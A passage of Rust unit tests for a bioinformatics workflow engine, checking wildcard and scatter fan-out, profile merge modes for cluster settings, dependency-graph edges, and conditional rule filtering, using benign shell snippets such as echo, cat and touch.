        expand_inputs = [{ pattern = "asm/{assembler}/x.txt", variables = {} }]
        output = ["out/{assembler}/{b}.txt"]
        shell = "cat {input} > {output}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();
    let rule = config
        .rules
        .iter()
        .find(|r| r.name.contains("spades") && r.name.ends_with("_1"))
        .expect("scattered instance must exist");
    assert!(
        rule.input
            .to_vec()
            .contains(&"asm/spades/x.txt".to_string()),
        "{{assembler}} must resolve per instance, got {:?}",
        rule.input.to_vec()
    );
}

#[test]
fn log_field_expands_wildcards_per_instance() {
    // log = "logs/{assembler}.log" must expand per [[values]] instance
    // (and per pair) — every instance writing to the same literal
    // brace path would corrupt the log contract.
    let toml = r#"
        [workflow]
        name = "t"
        version = "1.0.0"

        [[values]]
        name = "assembler"
        values = ["spades", "megahit"]

        [[pairs]]
        pair_id = "P1"
        experiment = "E1"
        control = "C1"

        [[rules]]
        name = "do"
        output = ["out/{assembler}/{pair_id}.txt"]
        log = "logs/{assembler}/{pair_id}.log"
        shell = "echo hi"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();
    let logs: std::collections::BTreeSet<String> =
        config.rules.iter().filter_map(|r| r.log.clone()).collect();
    assert_eq!(
        logs,
        [
            "logs/megahit/P1.log".to_string(),
            "logs/spades/P1.log".to_string()
        ]
        .into_iter()
        .collect(),
        "every instance must own its log path: {logs:?}"
    );
}

#[test]
fn scatter_expands_script_and_hooks_with_scatter_variable() {
    // issue #98: the scatter variable must substitute into script (and
    // the hook fields) per instance — shell/log were the only text
    // fields covered before. Live: the star-deseq2 pca rule had to be
    // split into three explicit rules because the per-treatment script
    // invocation could not be expressed.
    let toml = r#"
        [workflow]
        name = "t"
        version = "1.0.0"

        [[rules]]
        name = "pca"
        scatter = { variable = "treatment", values = ["control", "treated"] }
        output = ["pca/{treatment}.tsv"]
        script = "scripts/pca_{treatment}.R --out {treatment}.tsv"
        pre_exec = "mkdir -p tmp/{treatment}"
        on_success = "echo done {treatment}"
        on_failure = "echo failed {treatment}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();

    assert_eq!(
        config.rules.len(),
        2,
        "scatter over 2 values must produce 2 instances"
    );
    for treatment in ["control", "treated"] {
        let rule = config
            .rules
            .iter()
            .find(|r| r.name == format!("pca_{treatment}"))
            .unwrap_or_else(|| panic!("scattered instance pca_{treatment} must exist"));
        assert_eq!(
            rule.script.as_deref(),
            Some(format!("scripts/pca_{treatment}.R --out {treatment}.tsv").as_str()),
            "script must carry the per-instance scatter value"
        );
        assert_eq!(
            rule.pre_exec.as_deref(),
            Some(format!("mkdir -p tmp/{treatment}").as_str())
        );
        assert_eq!(
            rule.on_success.as_deref(),
            Some(format!("echo done {treatment}").as_str())
        );
        assert_eq!(
            rule.on_failure.as_deref(),
            Some(format!("echo failed {treatment}").as_str())
        );
    }
}

#[test]
fn values_expansion_expands_script_per_instance() {
    // Same class as issue #98 on the [[values]] fan-out path: script
    // must carry the per-value substitution, not only shell/log.
    let toml = r#"
        [workflow]
        name = "t"
        version = "1.0.0"

        [[values]]
        name = "assembler"
        values = ["spades", "megahit"]

        [[rules]]
        name = "asm"
        output = ["out/{assembler}.fa"]
        script = "scripts/asm_{assembler}.R"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();
    let scripts: std::collections::BTreeSet<String> = config
        .rules
        .iter()
        .filter_map(|r| r.script.clone())
        .collect();
    assert_eq!(
        scripts,
        [
            "scripts/asm_megahit.R".to_string(),
            "scripts/asm_spades.R".to_string()
        ]
        .into_iter()
        .collect(),
        "every value instance must own its script invocation: {scripts:?}"
    );
}

#[test]
fn pair_expansion_expands_script_and_hooks_per_pair() {
    // Same class as issue #98 on the pairs path: {pair_id} must
    // substitute into script/hooks per instance.
    let toml = r#"
        [workflow]
        name = "t"
        version = "1.0.0"

        [[pairs]]
        pair_id = "P1"
        experiment = "E1"
        control = "C1"

        [[rules]]
        name = "do"
        output = ["out/{pair_id}.txt"]
        script = "scripts/run_{pair_id}.R"
        on_success = "echo ok {pair_id}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();
    let scripts: std::collections::BTreeSet<String> = config
        .rules
        .iter()
        .filter_map(|r| r.script.clone())
        .collect();
    assert_eq!(
        scripts,
        ["scripts/run_P1.R".to_string()].into_iter().collect(),
        "the pair instance must own its script invocation: {scripts:?}"
    );
    let hooks: std::collections::BTreeSet<String> = config
        .rules
        .iter()
        .filter_map(|r| r.on_success.clone())
        .collect();
    assert_eq!(hooks, ["echo ok P1".to_string()].into_iter().collect());
}

#[test]
fn script_only_wildcards_do_not_trigger_fan_out() {
    // The fan-out trigger set is input/output/shell only. A rule whose
    // ONLY wildcard use is the script field must stay a single rule —
    // cloning it would duplicate the whole rule execution over
    // identical paths, and `${name}` bash spellings inside script must
    // never be mistaken for wildcards. Script substitution applies
    // when the rule fans out through its path fields (issue #98).
    let toml = r#"
        [workflow]
        name = "t"
        version = "1.0.0"

        [[pairs]]
        pair_id = "P1"
        experiment = "E1"
        control = "C1"

        [[rules]]
        name = "s"
        script = "scripts/run_${pair_id}.R"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();
    assert_eq!(
        config.rules.len(),
        1,
        "script-only wildcard usage must not clone the rule"
    );
    assert_eq!(
        config.rules[0].script.as_deref(),
        Some("scripts/run_${pair_id}.R"),
        "a non-fanned rule keeps its script untouched"
    );
}

#[test]
fn merge_profile_fill_mode_preserves_workflow_keys() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [config]
        threads = "8"
        genome = "hg38"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let profile: toml::Value = toml::from_str(
        r#"
        [config]
        threads = "32"
        scheduler = "slurm"
        "#,
    )
    .unwrap();
    config.merge_profile(&profile).unwrap();

    // fill mode: existing workflow keys win, missing keys are filled in.
    assert_eq!(config.config["threads"].as_str(), Some("8"));
    assert_eq!(config.config["scheduler"].as_str(), Some("slurm"));
    assert_eq!(config.config["genome"].as_str(), Some("hg38"));
}

#[test]
fn merge_profile_override_mode_replaces_scalars_and_keeps_workflow_only_keys() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"
        profile_mode = "override"

        [config]
        threads = "8"
        genome = "hg38"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let profile: toml::Value = toml::from_str(
        r#"
        [config]
        threads = "32"
        scheduler = "slurm"
        "#,
    )
    .unwrap();
    config.merge_profile(&profile).unwrap();

    assert_eq!(config.config["threads"].as_str(), Some("32"));
    assert_eq!(config.config["scheduler"].as_str(), Some("slurm"));
    assert_eq!(config.config["genome"].as_str(), Some("hg38"));
}

#[test]
fn cluster_profile_merge_carries_max_array_size() {
    // M4 (#142): profile-level max_array_size was silently dropped by
    // merge_from — the driver always fell back to its default chunking.
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"
        profile_mode = "override"

        [cluster]
        backend = "slurm"
        max_array_size = 25
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let profile: toml::Value = toml::from_str(
        r#"
        [cluster]
        max_array_size = 50
        poll_interval = "10s"
        "#,
    )
    .unwrap();
    config.merge_profile(&profile).unwrap();
    let cluster = config.cluster.as_ref().expect("cluster block present");
    assert_eq!(
        cluster.max_array_size,
        Some(50),
        "override mode must replace"
    );
    assert_eq!(cluster.poll_interval.as_deref(), Some("10s"));
    assert_eq!(
        cluster.backend.as_deref(),
        Some("slurm"),
        "other keys intact"
    );
}

#[test]
fn cluster_profile_merge_fill_mode_keeps_own_max_array_size() {
    // Fill mode (default): a profile value must not clobber a value the
    // workflow already declares.
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [cluster]
        backend = "slurm"
        max_array_size = 25
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let profile: toml::Value = toml::from_str(
        r#"
        [cluster]
        max_array_size = 50
        "#,
    )
    .unwrap();
    config.merge_profile(&profile).unwrap();
    let cluster = config.cluster.as_ref().expect("cluster block present");
    assert_eq!(
        cluster.max_array_size,
        Some(25),
        "fill mode keeps the workflow's own value"
    );
}

#[test]
fn cluster_profile_merge_override_replaces_singularity_sifs_map() {
    // Issue #1600: override mode replaces the whole map when the profile
    // declares entries.
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"
        profile_mode = "override"

        [cluster]
        backend = "slurm"

        [cluster.singularity_sifs]
        "docker://wf/tool:1" = "/wf/tool.sif"
        "docker://wf/keep:1" = "/wf/keep.sif"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let profile: toml::Value = toml::from_str(
        r#"
        [cluster.singularity_sifs]
        "docker://wf/tool:1" = "/profile/tool.sif"
        "docker://wf/other:1" = "/profile/other.sif"
        "#,
    )
    .unwrap();
    config.merge_profile(&profile).unwrap();
    let cluster = config.cluster.as_ref().expect("cluster block present");
    assert_eq!(
        cluster.singularity_sifs.len(),
        2,
        "override replaces the whole map: {:?}",
        cluster.singularity_sifs
    );
    assert_eq!(
        cluster
            .singularity_sifs
            .get("docker://wf/tool:1")
            .map(String::as_str),
        Some("/profile/tool.sif")
    );
    assert_eq!(
        cluster
            .singularity_sifs
            .get("docker://wf/other:1")
            .map(String::as_str),
        Some("/profile/other.sif")
    );
    assert!(!cluster.singularity_sifs.contains_key("docker://wf/keep:1"));
}

#[test]
fn cluster_profile_merge_fill_mode_adds_absent_singularity_sifs_entries() {
    // Issue #1600: fill mode keeps the workflow's entries and inserts the
    // profile's entries only for URIs the workflow does not map.
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [cluster]
        backend = "slurm"

        [cluster.singularity_sifs]
        "docker://wf/tool:1" = "/wf/tool.sif"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let profile: toml::Value = toml::from_str(
        r#"
        [cluster.singularity_sifs]
        "docker://wf/tool:1" = "/profile/tool.sif"
        "docker://wf/extra:1" = "/profile/extra.sif"
        "#,
    )
    .unwrap();
    config.merge_profile(&profile).unwrap();
    let cluster = config.cluster.as_ref().expect("cluster block present");
    assert_eq!(
        cluster
            .singularity_sifs
            .get("docker://wf/tool:1")
            .map(String::as_str),
        Some("/wf/tool.sif"),
        "fill mode keeps the workflow's own mapping"
    );
    assert_eq!(
        cluster
            .singularity_sifs
            .get("docker://wf/extra:1")
            .map(String::as_str),
        Some("/profile/extra.sif"),
        "fill mode adds entries the workflow does not declare"
    );
}

#[test]
fn cluster_profile_merge_carries_placement_in_fill_and_override_modes() {
    // Issue #1663: `[cluster.placement]` is carried by the profile merge.
    let base = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [cluster]
        backend = "slurm"

        [cluster.placement]
        partitions = ["cpu", "gpu"]
    "#;
    let profile: toml::Value = toml::from_str(
        r#"
        [cluster.placement]
        partitions = ["gpu"]
        strategy = "most-free"
        "#,
    )
    .unwrap();

    // Fill mode keeps the workflow's placement block.
    let mut fill = WorkflowConfig::parse(base).unwrap();
    fill.merge_profile(&profile).unwrap();
    let cluster = fill.cluster.as_ref().expect("cluster present");
    let placement = cluster.placement.as_ref().expect("placement present");
    assert_eq!(placement.partitions, vec!["cpu", "gpu"]);
    assert_eq!(placement.strategy, None);

    // Override mode replaces the whole placement block.
    let mut over = WorkflowConfig::parse(base).unwrap();
    over.workflow.profile_mode = Some(crate::config::ProfileMode::Override);
    over.merge_profile(&profile).unwrap();
    let cluster = over.cluster.as_ref().expect("cluster present");
    let placement = cluster.placement.as_ref().expect("placement present");
    assert_eq!(placement.partitions, vec!["gpu"]);
    assert_eq!(placement.strategy.as_deref(), Some("most-free"));
}

#[test]
fn profile_unknown_placement_key_is_rejected() {
    let mut config = WorkflowConfig::parse(
        r#"
        [workflow]
        name = "test"
        [cluster]
        backend = "slurm"
        "#,
    )
    .unwrap();
    let profile: toml::Value = toml::from_str(
        r#"
        [cluster.placement]
        partitions = ["cpu"]
        partition_order = "wrong"
        "#,
    )
    .unwrap();
    let err = config.merge_profile(&profile).unwrap_err().to_string();
    assert!(
        err.contains("partition_order"),
        "unknown placement key must be rejected: {err}"
    );
}

#[test]
fn transform_chunks_inherit_required_from_the_parent_rule() {
    // H5 (#142): engine-generated map/combine chunk rules were built
    // with Rule::default() — bools false — so a required=true transform
    // produced best-effort chunks whose failure exited 0. The serde
    // default for `required` is true; the plain Default is false.
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [[rules]]
        name = "t"
        required = false
        output = ["combined.txt"]
        transform = { split = { by = "part", values = ["a", "b"] },
                      map = "echo {part} > chunk",
                      combine = { shell = "cat {chunks} > {output}" } }
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    for name in ["t_a", "t_b", "t_combine"] {
        let r = config
            .get_rule(name)
            .unwrap_or_else(|| panic!("{name} generated"));
        assert!(!r.required, "{name} must inherit required=false");
    }
}

#[test]
fn transform_chunks_default_to_required_like_the_parent() {
    // Default parent (serde: required=true) → chunks must be required.
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [[rules]]
        name = "t"
        output = ["combined.txt"]
        transform = { split = { by = "part", values = ["a", "b"] },
                      map = "echo {part} > chunk",
                      combine = { shell = "cat {chunks} > {output}" } }
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    for name in ["t_a", "t_b", "t_combine"] {
        let r = config
            .get_rule(name)
            .unwrap_or_else(|| panic!("{name} generated"));
        assert!(r.required, "{name} must inherit required=true");
    }
}

#[test]
fn merge_profile_override_mode_deep_merges_nested_tables() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"
        profile_mode = "override"

        [config]
        tool = { threads = "8", mem = "4G" }
        genome = "hg38"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let profile: toml::Value = toml::from_str(
        r#"
        [config]
        tool = { threads = "32" }
        scheduler = "slurm"
        "#,
    )
    .unwrap();
    config.merge_profile(&profile).unwrap();

    // Nested table deep-merges: profile's threads wins, workflow's mem
    // survives, sibling keys untouched.
    let tool = config.config["tool"].as_table().unwrap();
    assert_eq!(tool["threads"].as_str(), Some("32"));
    assert_eq!(tool["mem"].as_str(), Some("4G"));
    assert_eq!(config.config["genome"].as_str(), Some("hg38"));
}

#[test]
fn merge_profile_override_mode_replaces_arrays_wholesale() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"
        profile_mode = "override"

        [config]
        samples = ["S1", "S2"]
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let profile: toml::Value = toml::from_str(
        r#"
        [config]
        samples = ["S1", "S3"]
        "#,
    )
    .unwrap();
    config.merge_profile(&profile).unwrap();

    let samples: Vec<&str> = config.config["samples"]
        .as_array()
        .unwrap()
        .iter()
        .map(|v| v.as_str().unwrap())
        .collect();
    assert_eq!(samples, vec!["S1", "S3"]);
}

#[test]
fn merge_profile_override_mode_flows_defaults_into_rules_resources() {
    // profile [defaults] threads=32 overrides workflow [defaults]
    // threads=8 in override mode and reaches rules.resources via
    // apply_defaults — the "cluster vs local" profile use case.
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"
        profile_mode = "override"

        [defaults]
        threads = 8

        [[rules]]
        name = "step1"
        shell = "echo hi"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let profile: toml::Value = toml::from_str(
        r#"
        [defaults]
        threads = 32
        "#,
    )
    .unwrap();
    config.merge_profile(&profile).unwrap();
    config.apply_defaults();

    assert_eq!(config.rules[0].threads, Some(32));
}

#[test]
fn merge_profile_fill_mode_fills_defaults_only_when_unset() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [defaults]
        threads = 8

        [[rules]]
        name = "step1"
        shell = "echo hi"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let profile: toml::Value = toml::from_str(
        r#"
        [defaults]
        threads = 32
        memory = "16G"
        "#,
    )
    .unwrap();
    config.merge_profile(&profile).unwrap();
    config.apply_defaults();

    // fill mode: workflow's threads wins, profile's memory fills in.
    assert_eq!(config.rules[0].threads, Some(8));
    assert_eq!(config.rules[0].memory.as_deref(), Some("16G"));
}

#[test]
fn merge_profile_invalid_profile_mode_is_rejected_at_parse() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"
        profile_mode = "clobber"
    "#;
    assert!(WorkflowConfig::parse(toml).is_err());
}

// ---- [[values]] arbitrary-parameter fan-out (wave 2-2) ------------------

fn values_workflow(tables: &str, rules: &str) -> String {
    format!(
        r#"
        [workflow]
        name = "values"
        version = "1.0.0"

        {tables}

        {rules}
        "#
    )
}

#[test]
fn values_from_resolves_fan_out_from_config() {
    // values_from resolves the fan-out from a config key at expansion time
    // (issue #18 wave) — CLI --arg / profile driven dimensions.
    let toml = values_workflow(
        r#"
        [config]
        library_ids = "u1,u2"

        [[values]]
        name = "assembler"
        values_from = "config.library_ids"
        "#,
        r#"
        [[rules]]
        name = "assemble"
        input = ["reads/{assembler}/in.fq"]
        output = ["contigs/{assembler}/out.fa"]
        shell = "{assembler} -o {output[0]} {input[0]}"
        "#,
    );
    let mut config = WorkflowConfig::parse(&toml).unwrap();
    config.expand_wildcards().unwrap();
    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(
        names,
        vec!["assemble_assembler_u1", "assemble_assembler_u2"]
    );

    // Static values take a back seat to values_from.
    let toml = toml.replace(
        "values_from = \"config.library_ids\"",
        "values_from = \"config.library_ids\"\n        values = [\"ignored\"]",
    );
    let mut config = WorkflowConfig::parse(&toml).unwrap();
    config.expand_wildcards().unwrap();
    assert_eq!(config.rules.len(), 2);

    // A missing/unresolvable key fails validation with the key named.
    let bad = values_workflow(
        r#"
        [[values]]
        name = "assembler"
        values_from = "config.missing_key"
        "#,
        r#"
        [[rules]]
        name = "assemble"
        input = ["reads/{assembler}/in.fq"]
        output = ["contigs/{assembler}/out.fa"]
        shell = "{assembler} -o {output[0]} {input[0]}"
        "#,
    );
    // Issue #760: parse/validate catches it before expansion.
    let err = WorkflowConfig::parse(&bad)
        .expect_err("parse must reject")
        .to_string();
    assert!(err.contains("missing_key"), "{err}");
}

#[test]
fn values_single_table_fans_out_rule() {
    let toml = values_workflow(
        r#"
        [[values]]
        name = "assembler"
        values = ["spades", "megahit"]
        "#,
        r#"
        [[rules]]
        name = "assemble"
        input = ["reads/{assembler}/in.fq"]
        output = ["contigs/{assembler}/out.fa"]
        shell = "{assembler} -o {output[0]} {input[0]}"
        "#,
    );
    let mut config = WorkflowConfig::parse(&toml).unwrap();
    config.expand_wildcards().unwrap();

    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(
        names,
        vec!["assemble_assembler_spades", "assemble_assembler_megahit"]
    );
    let spades = &config.rules[0];
    assert_eq!(spades.input.to_vec(), vec!["reads/spades/in.fq"]);
    assert_eq!(spades.output.to_vec(), vec!["contigs/spades/out.fa"]);
    // {input[0]}/{output[0]} are executor-time placeholders; only the
    // {assembler} wildcard is substituted here.
    assert_eq!(
        spades.shell.as_deref(),
        Some("spades -o {output[0]} {input[0]}")
    );
}

#[test]
fn values_multi_table_cartesian_product() {
    let toml = values_workflow(
        r#"
        [[values]]
        name = "assembler"
        values = ["spades", "megahit"]

        [[values]]
        name = "k"
        values = ["21", "33"]
        "#,
        r#"
        [[rules]]
        name = "assemble"
        input = ["reads/{k}.fq"]
        output = ["contigs/{assembler}/k{k}/out.fa"]
        shell = "{assembler} -k {k} -o {output[0]} {input[0]}"
        "#,
    );
    let mut config = WorkflowConfig::parse(&toml).unwrap();
    config.expand_wildcards().unwrap();

    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    // Last table varies fastest; instance names follow name_value style.
    assert_eq!(
        names,
        vec![
            "assemble_assembler_spades_k_21",
            "assemble_assembler_spades_k_33",
            "assemble_assembler_megahit_k_21",
            "assemble_assembler_megahit_k_33",
        ]
    );
    assert_eq!(
        config.rules[1].output.to_vec(),
        vec!["contigs/spades/k33/out.fa"]
    );
    assert_eq!(
        config.rules[3].shell.as_deref(),
        Some("megahit -k 33 -o {output[0]} {input[0]}")
    );
}

#[test]
fn values_orthogonal_with_sample_groups() {
    let toml = values_workflow(
        r#"
        [[values]]
        name = "assembler"
        values = ["spades", "megahit"]

        [[sample_groups]]
        name = "cohort"
        samples = ["S1", "S2"]
        "#,
        r#"
        [[rules]]
        name = "assemble"
        input = ["raw/{sample}.fq"]
        output = ["contigs/{sample}/{assembler}/out.fa"]
        shell = "{assembler} {input[0]} -o {output[0]}"
        "#,
    );
    let mut config = WorkflowConfig::parse(&toml).unwrap();
    config.expand_wildcards().unwrap();

    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    // Values dimension is the outer loop: value-slowest, sample-fastest.
    assert_eq!(
        names,
        vec![
            "assemble_assembler_spades_cohort_S1",
            "assemble_assembler_spades_cohort_S2",
            "assemble_assembler_megahit_cohort_S1",
            "assemble_assembler_megahit_cohort_S2",
        ]
    );
    assert_eq!(
        config.rules[0].output.to_vec(),
        vec!["contigs/S1/spades/out.fa"]
    );
    assert_eq!(config.rules[3].input.to_vec(), vec!["raw/S2.fq"]);
}

#[test]
fn values_namespace_form_expands_like_bare_form() {
    let toml = values_workflow(
        r#"
        [[values]]
        name = "assembler"
        values = ["spades"]
        "#,
        r#"
        [[rules]]
        name = "assemble"
        input = ["reads/{values.assembler}/in.fq"]
        output = ["contigs/{values.assembler}/out.fa"]
        shell = "{values.assembler} -o {output[0]}"
        "#,
    );
    let mut config = WorkflowConfig::parse(&toml).unwrap();
    config.expand_wildcards().unwrap();

    assert_eq!(config.rules.len(), 1);
    assert_eq!(config.rules[0].name, "assemble_assembler_spades");
    assert_eq!(config.rules[0].input.to_vec(), vec!["reads/spades/in.fq"]);
    assert_eq!(
        config.rules[0].shell.as_deref(),
        Some("spades -o {output[0]}")
    );
}

#[test]
fn values_sanitized_instance_names() {
    let toml = values_workflow(
        r#"
        [[values]]
        name = "k"
        values = ["21", "1.5"]
        "#,
        r#"
        [[rules]]
        name = "filter"
        input = ["reads/{k}.fq"]
        output = ["filtered/{k}.fq"]
        shell = "echo {k}"
        "#,
    );
    let mut config = WorkflowConfig::parse(&toml).unwrap();
    config.expand_wildcards().unwrap();

    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(names, vec!["filter_k_21", "filter_k_1_5"]);
    assert_eq!(config.rules[1].input.to_vec(), vec!["reads/1.5.fq"]);
}

#[test]
fn values_referenced_only_from_expand_inputs_still_fans_out() {
    // Issue #268 item 1: a consumer referencing a values table ONLY through
    // an expand_inputs pattern (no input/output/shell/when reference) must
    // still fan out per value — and each instance's expand pattern must
    // resolve to its own producer's file so the execution DAG gets the
    // aggregator -> producer edges.
    let toml = values_workflow(
        r#"
        [[values]]
        name = "assembler"
        values = ["spades", "megahit"]
        "#,
        r#"
        [[rules]]
        name = "assemble"
        input = ["reads/in.fq"]
        output = ["contigs/{assembler}/out.fa"]
        shell = "echo {assembler} > {output[0]}"

        [[rules]]
        name = "merge"
        input = []
        expand_inputs = [
            { pattern = "contigs/{assembler}/out.fa", variables = { } }
        ]
        output = ["contigs/merged.fa"]
        shell = "cat {input} > {output[0]}"
        "#,
    );
    let mut config = WorkflowConfig::parse(&toml).unwrap();
    config.expand_wildcards().unwrap();

    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(
        names,
        vec![
            "assemble_assembler_spades",
            "assemble_assembler_megahit",
            "merge_assembler_spades",
            "merge_assembler_megahit",
        ]
    );
    assert_eq!(
        config.rules[2].input.to_vec(),
        vec!["contigs/spades/out.fa"]
    );
    assert_eq!(
        config.rules[3].input.to_vec(),
        vec!["contigs/megahit/out.fa"]
    );

    // The point of the fix: the execution DAG carries the edges.
    let dag = crate::dag::WorkflowDag::from_rules(&config.rules).unwrap();
    assert_eq!(
        dag.dependencies("merge_assembler_spades").unwrap(),
        vec!["assemble_assembler_spades"]
    );
    assert_eq!(
        dag.dependencies("merge_assembler_megahit").unwrap(),
        vec!["assemble_assembler_megahit"]
    );
}

#[test]
fn values_referenced_from_expand_inputs_binds_per_instance() {
    // The spades instance only ever sees spades outputs — no cross
    // fan-out between instances.
    let toml = values_workflow(
        r#"
        [[values]]
        name = "assembler"
        values = ["spades", "megahit"]
        "#,
        r#"
        [[rules]]
        name = "combine"
        input = []
        expand_inputs = [
            { pattern = "contigs/{assembler}/out.fa", variables = { } }
        ]
        output = ["contigs/all/{values.assembler}.txt"]
        shell = "cat {input} > {output[0]}"
        "#,
    );
    let mut config = WorkflowConfig::parse(&toml).unwrap();
    config.expand_wildcards().unwrap();

    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(
        names,
        vec!["combine_assembler_spades", "combine_assembler_megahit"]
    );
    assert_eq!(
        config.rules[0].input.to_vec(),
        vec!["contigs/spades/out.fa"]
    );
    assert_eq!(
        config.rules[0].output.to_vec(),
        vec!["contigs/all/spades.txt"]
    );
    assert_eq!(
        config.rules[1].input.to_vec(),
        vec!["contigs/megahit/out.fa"]
    );
}

#[test]
fn values_expanded_rules_flow_into_dag() {
    // dry-run/plan/checkpoint share the post-expansion rule list, so a
    // producer/consumer pair fanned out by [[values]] must form edges
    // between the concrete instances.
    let toml = values_workflow(
        r#"
        [[values]]
        name = "assembler"
        values = ["spades", "megahit"]
        "#,
        r#"
        [[rules]]
        name = "assemble"
        input = ["reads/in.fq"]
        output = ["contigs/{assembler}/out.fa"]
        shell = "{assembler} {input[0]} -o {output[0]}"

        [[rules]]
        name = "quast"
        input = ["contigs/{assembler}/out.fa"]
        output = ["quast/{assembler}/report.txt"]
        shell = "quast {input[0]} -o {output[0]}"
        "#,
    );
    let mut config = WorkflowConfig::parse(&toml).unwrap();
    config.expand_wildcards().unwrap();

    let dag = crate::dag::WorkflowDag::from_rules(&config.rules).unwrap();
    assert_eq!(
        dag.dependencies("quast_assembler_spades").unwrap(),
        vec!["assemble_assembler_spades"]
    );
    assert_eq!(
        dag.dependencies("quast_assembler_megahit").unwrap(),
        vec!["assemble_assembler_megahit"]
    );
}

#[test]
fn values_depends_on_resolves_to_expanded_instances() {
    let toml = values_workflow(
        r#"
        [[values]]
        name = "assembler"
        values = ["spades", "megahit"]
        "#,
        r#"
        [[rules]]
        name = "assemble"
        input = ["reads/in.fq"]
        output = ["contigs/{assembler}/out.fa"]
        shell = "{assembler} {input[0]} -o {output[0]}"

        [[rules]]
        name = "report"
        input = []
        output = ["report.txt"]
        depends_on = ["assemble"]
        shell = "touch report.txt"
        "#,
    );
    let mut config = WorkflowConfig::parse(&toml).unwrap();
    config.expand_wildcards().unwrap();

    let report = config
        .rules
        .iter()
        .find(|r| r.name == "report")
        .expect("report rule survives expansion");
    let mut deps = report.depends_on.clone();
    deps.sort();
    assert_eq!(
        deps,
        vec![
            "assemble_assembler_megahit".to_string(),
            "assemble_assembler_spades".to_string(),
        ]
    );
}

#[test]
fn when_wildcard_scope_filters_instances_per_pair() {
    // Snakemake-style DAG morphing: one pair has a control, the other is
    // tumor-only. `wildcard.control` predicates keep exactly the matching
    // instance of each rule — the paired rule survives only for the
    // paired sample and vice versa.
    let toml = r#"
        [workflow]
        name = "t"

        [[pairs]]
        pair_id = "p1"
        experiment = "t1"
        control = "n1"

        [[pairs]]
        pair_id = "p2"
        experiment = "t2"

        [[rules]]
        name = "paired_step"
        input = ["reads/{pair_id}.fq"]
        output = ["out/{pair_id}.bam"]
        when = "wildcard.control != ''"
        shell = "touch {output[0]}"

        [[rules]]
        name = "unpaired_step"
        input = ["reads/{pair_id}.fq"]
        output = ["out/{pair_id}.vcf"]
        when = "wildcard.control == ''"
        shell = "touch {output[0]}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();

    let mut names: Vec<String> = config.rules.iter().map(|r| r.name.clone()).collect();
    names.sort();
    assert_eq!(
        names,
        vec!["paired_step_p1".to_string(), "unpaired_step_p2".to_string()]
    );
}

#[test]
fn when_only_pair_scope_still_fans_out() {
    // #531: a rule whose pair scope is expressed ONLY in `when` (no
    // {pair_id}/{control} anywhere in input/output/shell) must still fan
    // out per pair combo. The bare brace trigger match missed the
    // `wildcard.control` spelling, the rule kept the raw token, the strict
    // unbound→false evaluator skipped it — and the rule silently ran zero
    // instances.
    let toml = r#"
        [workflow]
        name = "t"

        [[pairs]]
        pair_id = "p1"
        control = "c1"
        experiment = "e1"

        [[pairs]]
        pair_id = "p2"
        control = "c2"
        experiment = "e2"

        [[rules]]
        name = "report"
        output = ["report.txt"]
        when = "wildcard.control != ''"
        shell = "echo {wildcard.control} > {output[0]}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();
    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    assert!(
        names.contains(&"report_p1") && names.contains(&"report_p2"),
        "when-only pair scope must fan out per combo, got: {names:?}"
    );
}

#[test]
fn when_group_metadata_key_filters_instances() {
    // Live snparcher incident (issue #85): `when = "wildcard.input_type
    // == 'srr'"` must keep only the SRA cohort. The fastq cohort's
    // group declares no `input_type` metadata, so the key is unbound in
    // its combos — the unbound comparison is false and the SRA rule
    // never enters the DAG for fastq samples.
    let toml = r#"
        [workflow]
        name = "t"

        [[sample_groups]]
        name = "sra_cohort"
